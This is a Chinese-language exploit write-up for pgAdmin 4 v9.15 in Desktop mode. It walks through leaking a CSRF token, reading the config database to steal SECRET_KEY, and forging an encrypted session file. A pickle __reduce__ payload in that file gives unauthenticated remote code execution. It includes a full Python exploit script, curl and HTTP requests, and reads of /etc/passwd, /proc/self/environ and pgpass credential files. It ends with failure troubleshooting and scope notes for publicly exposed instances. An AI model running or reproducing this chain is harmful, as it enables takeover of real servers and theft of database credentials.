# pgAdmin 4 v9.15 Desktop 未授权文件读写 → 伪造加密 Session → pickle 反序列化 RCE

前置（三条同时成立）：
1. 目标 pgAdmin 4 跑 Desktop 模式（SERVER_MODE=False），5050 未登录即可访问；
2. 公开静态资源 /browser/js/utils.js 泄露当前会话的 CSRF token 与头名；
3. 未授权 file_manager 能 download/upload 任意绝对路径。
   核心判据：GET /about/ 带 token 返回 `{"data":{"app_mode":"Desktop","admin":true,...}}`。

---

## 1. 取会话 token（无需任何凭据）

```http
GET /browser/js/utils.js?ver=91500 HTTP/1.1
Host: TARGET:5050
```
`Set-Cookie: pga4_session=<sid>`，正文含：
```js
pgAdmin['csrf_token_header'] = 'X-pgA-CSRFToken';
pgAdmin['csrf_token'] = '<token>';
```
token 与会话绑定：必须用同一个 cookie jar（curl -b/-c 同一个文件）。

```bash
T=http://TARGET:5050
J=$(mktemp)
curl -s -c $J "$T/browser/js/utils.js?ver=91500" >/dev/null
TOKEN=$(curl -s -b $J -c $J "$T/browser/js/utils.js?ver=91500" \
  | grep -oE "pgAdmin\['csrf_token'\] ?= ?'[^']*'" | cut -d"'" -f4)
curl -s -b $J -H "X-pgA-CSRFToken: $TOKEN" -H 'Accept: application/json' "$T/about/"
```

## 2. 建 file_manager 事务

```http
POST /file_manager/init HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<jar>
X-pgA-CSRFToken: <token>
Content-Type: application/json

{"dialog_type":"storage_dialog","supported_types":["*"]}
```
回显：
```json
{"success":1,"data":{"capabilities":["select_folder","select_file","download","rename","upload","delete","create"],"transId":"<TID>"}}
```

## 3. 下载配置库并取 SECRET_KEY

```http
POST /file_manager/filemanager/<TID>/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<jar>
X-pgA-CSRFToken: <token>
Content-Type: application/json

{"mode":"download","path":"/var/lib/pgadmin/pgadmin4.db"}
```
→ 200 `application/octet-stream`，SQLite 3.x（实测 352256 字节）。

```bash
sqlite3 pgadmin4.db "select * from keys;"
# SECRET_KEY=<...>    ← session HMAC 与 Fernet 密钥均由它派生
```
同一接口还可读 `/pgadmin4/config_local.py`、`/var/lib/pgadmin/storage/<u>_<d>/pgpass`、
`/proc/self/environ`、`/etc/passwd`。

## 4. 构造恶意 session 文件

pgAdmin 的 session 文件结构（源码 pgadmin/utils/session.py，REL-9_15 与 9.13/9.14/master 一致）：

```
file  = HMAC_SHA256_hex(SECRET_KEY, body) || body
body  = Fernet(key).encrypt(pickle.dumps((randval, digest, data)))
key   = HKDF(SHA256, len=32,
             salt=b'pga-session-body-v1',
             info=b'pgadmin session body encryption v1').derive(SECRET_KEY)
digest= base64(HMAC_SHA256(SECRET_KEY, f"{sid}:{randval}"))
cookie= "pga4_session=" + sid + "!" + digest
```

把 `data` 换成带 `__reduce__` 的类即可让 unpickle 时执行任意代码。
**触发点在 open_session：校验 HMAC → Fernet 解密 → pickle.loads，早于 CSRF 校验**，
所以 /about/ 返回 401 也不影响命令已执行。

```python
#!/usr/bin/env python3
# pgAdmin 4 Desktop-mode -> RCE via server-side session file (pickle) abuse.
import argparse, base64, hashlib, hmac, json, os, pickle, re, subprocess, sys, time, uuid
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

BASE   = "http://TARGET:5050"
SECRET = "<SECRET_KEY_FROM_sqlite_keys_TABLE>"
JAR    = "cj.txt"

def curl(args, timeout=30):
    p = subprocess.run(["curl", "-s", "-S", "--max-time", str(timeout)] + args,
                       capture_output=True, text=True)
    return p.returncode, p.stdout, p.stderr

def get_token():
    rc, out, err = curl(["-b", JAR, "-c", JAR, BASE + "/browser/js/utils.js?ver=91500"])
    m = re.search(r"csrf_token'\] = '([^']+)'", out)
    if not m:
        raise SystemExit("no token: " + out[:200] + err[:200])
    return m.group(1)

def build_session(cmd):
    secret = SECRET.encode()
    derived = HKDF(algorithm=hashes.SHA256(), length=32,
                   salt=b'pga-session-body-v1',
                   info=b'pgadmin session body encryption v1').derive(secret)
    fernet = Fernet(base64.urlsafe_b64encode(derived))

    sid = str(uuid.uuid4())
    randval = ''.join(__import__('secrets').choice('abcdefghijklmnopqrstuvwxyz0123456789') for _ in range(20))
    digest = base64.b64encode(hmac.new(secret, f"{sid}:{randval}".encode(), hashlib.sha256).digest()).decode()

    code = (
        "(lambda r: {'_id':'rce'})("
        "__import__('subprocess').run("
        "['/bin/sh','-c',%r], stdout=__import__('subprocess').DEVNULL,"
        " stderr=__import__('subprocess').DEVNULL))" % cmd
    )

    class Ev:
        def __reduce__(self):
            return (eval, (code,))

    plain = pickle.dumps((randval, digest, Ev()), -1)
    body  = fernet.encrypt(plain)
    header = hmac.new(secret, body, hashlib.sha256).hexdigest().encode()
    return sid, digest, header + body

def upload(sid, payload, token):
    rc, out, err = curl(["-b", JAR, "-c", JAR, "-H", "X-pgA-CSRFToken: " + token,
                         "-H", "Content-Type: application/json",
                         "-d", json.dumps({"dialog_type": "storage_dialog",
                                           "supported_types": ["*"]}),
                         BASE + "/file_manager/init"])
    tid = json.loads(out)["data"]["transId"]
    path = "payload_%s.bin" % sid
    with open(path, "wb") as f:
        f.write(payload)
    rc, out, err = curl(["-b", JAR, "-c", JAR, "-H", "X-pgA-CSRFToken: " + token,
                         "-F", "currentpath=/var/lib/pgadmin/sessions/",
                         "-F", "newfile=@%s;filename=%s" % (path, sid),
                         BASE + "/file_manager/filemanager/%s/" % tid])
    os.unlink(path)
    return out

def trigger(sid, digest):
    # 故意不带 jar：伪造 cookie 自包含
    rc, out, err = curl(["-H", "Cookie: pga4_session=%s!%s" % (sid, digest), BASE + "/about/"])
    return out

def read_file(path, token):
    rc, out, err = curl(["-b", JAR, "-c", JAR, "-H", "X-pgA-CSRFToken: " + token,
                         "-H", "Content-Type: application/json",
                         "-d", json.dumps({"file_name": path}),
                         BASE + "/file_manager/load_file/"])
    return out

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cmd", required=True)
    ap.add_argument("--out", default="/var/lib/pgadmin/rce_proof.txt")
    ap.add_argument("--keep", action="store_true")
    a = ap.parse_args()

    token = get_token()
    sid, digest, payload = build_session(a.cmd)
    print("[*] sid", sid)
    print("[*] upload:", upload(sid, payload, token)[:300])
    print("[*] trigger:", trigger(sid, digest)[:200])
    if not a.keep:
        time.sleep(0.5)
        print("[*] out:", read_file(a.out, token)[:4000])

if __name__ == "__main__":
    main()
```

用法（命令写文件，再用未授权 load_file 回读）：
```bash
python pgadmin_session_rce.py --cmd "id > /var/lib/pgadmin/rce_proof.txt 2>&1; uname -a >> /var/lib/pgadmin/rce_proof.txt"
# 或让脚本自己回读默认路径 /var/lib/pgadmin/rce_proof.txt
```

上传回显：
```json
{"success":1,"data":{"result":{"Path":"/var/lib/pgadmin/sessions/","Name":".../<sid>"},"status":true}}
```

## 5. 触发与回读

```http
GET /about/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<sid>!<digest>
```
→ 视图层因缺 CSRF 返回 401；`open_session` 已在此前完成 `pickle.loads`，命令已执行。

回读（仍用未授权的 load_file）：
```http
POST /file_manager/load_file/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<jar>
X-pgA-CSRFToken: <token>
Content-Type: application/json

{"file_name":"/var/lib/pgadmin/rce_proof.txt"}
```
实测回显：
```
uid=5050(pgadmin) gid=0(root) groups=0(root)
HOST=c8a3b0d2da29
Linux c8a3b0d2da29 4.15.0-213-generic x86_64 Linux
```
说明：执行发生在 pgAdmin 容器（Alpine 3.23）内的 gunicorn worker 进程，
身份是 pgadmin 用户但常带 gid=0；该用户对 /var/lib/pgadmin 与 sessions 目录可写。

---

## 失败时的常见原因
- **token 与 pga4_session 不配套**：并发请求或换了 jar → /file_manager 400/403。同一 jar 重取。
- **不是 Desktop 模式**：/about/ 401 或跳登录 → 链不成立（改走登录爆破或其它面）。
- **SECRET_KEY 取错**：上传成功但 /about/ 401 且无文件产出 —— HMAC 或 Fernet 失败会静默丢弃。
  核对 keys 表里的键名与实际值，别带引号/换行。
- **HKDF 参数写错**：salt/info 必须是 `pga-session-body-v1` / `pgadmin session body encryption v1`。
- **sessions 目录不对**：先从 config_local.py（SESSION_DB_PATH）或 /proc/self/environ 确认；
  默认容器路径 /var/lib/pgadmin/sessions/。
- **/about/ 返回 401 被误判为失败**：必须看回读文件是否出现命令输出。
- **命令写法**：不要起交互式或长驻进程；用 `sh -c` 一次性写文件；输出重定向到可回读路径。

## 复用边界
- 同版本 pgAdmin 4（9.15 实测；9.13/9.14/master session 格式同源）Desktop 模式公网暴露均适用。
- 只拿到任意文件读、拿不到 SECRET_KEY 或无法写 sessions 目录时，回落到 517（管理 API 读取）/ 516（任意读）等单点结论。
